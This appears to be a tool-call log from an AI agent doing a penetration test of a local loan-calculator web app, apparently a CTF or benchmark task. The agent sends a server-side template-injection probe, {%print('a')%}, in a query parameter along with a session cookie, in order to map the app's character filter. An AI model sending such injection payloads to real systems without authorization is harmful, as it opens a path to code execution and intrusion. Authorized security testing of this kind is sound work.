# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-3
- **Identifier**: probe_single_quote_filter
- **Call ID**: 3JD2sJqEPW9QZ4ujA1ugSDuQKVG

## Parameters

Parameter generation took **15.64s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "identifier": "probe_single_quote_filter",
  "params": {
    "url": "http://127.0.0.1:32848/total_loan_payments",
    "method": "GET",
    "query-params": "principal={%print('a')%}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI",
    "https": "auto",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10
  },
  "call_expectations": "~3s, if 'forbidden characters' then single quote is blacklisted; if 'not a number' then quotes pass filter (result 'a' is not numeric but filter cleared); if 200 then something unexpected"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI'
https: auto
method: GET
query-params: principal={%print('a')%}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32848/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32848/total_loan_payments)
[info] request packet (324 bytes):
GET /total_loan_payments?principal=%7B%25print%28%27a%27%29%25%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32848
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI


[info] remote 127.0.0.1:32848 is open
[info] dns: 200ns, connect: 305.936µs, server: 3.941108ms, total: 5.214331ms
[info] response: HTTP/1.1 400 BAD REQUEST (body size: 48)
[info] request packet [size:324] saved to /home/djx/yakit-projects/temp/http-request-1279863490.txt
[info] response packet [size:302] saved to /home/djx/yakit-projects/temp/http-response-4291381429.txt
[info] response packet (302 bytes):
HTTP/1.1 400 BAD REQUEST
Date: Fri, 04 Dec 2026 02:52:26 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 48

Computed `loan_principal` value is not a number.
``````````

## STDERR

(empty)
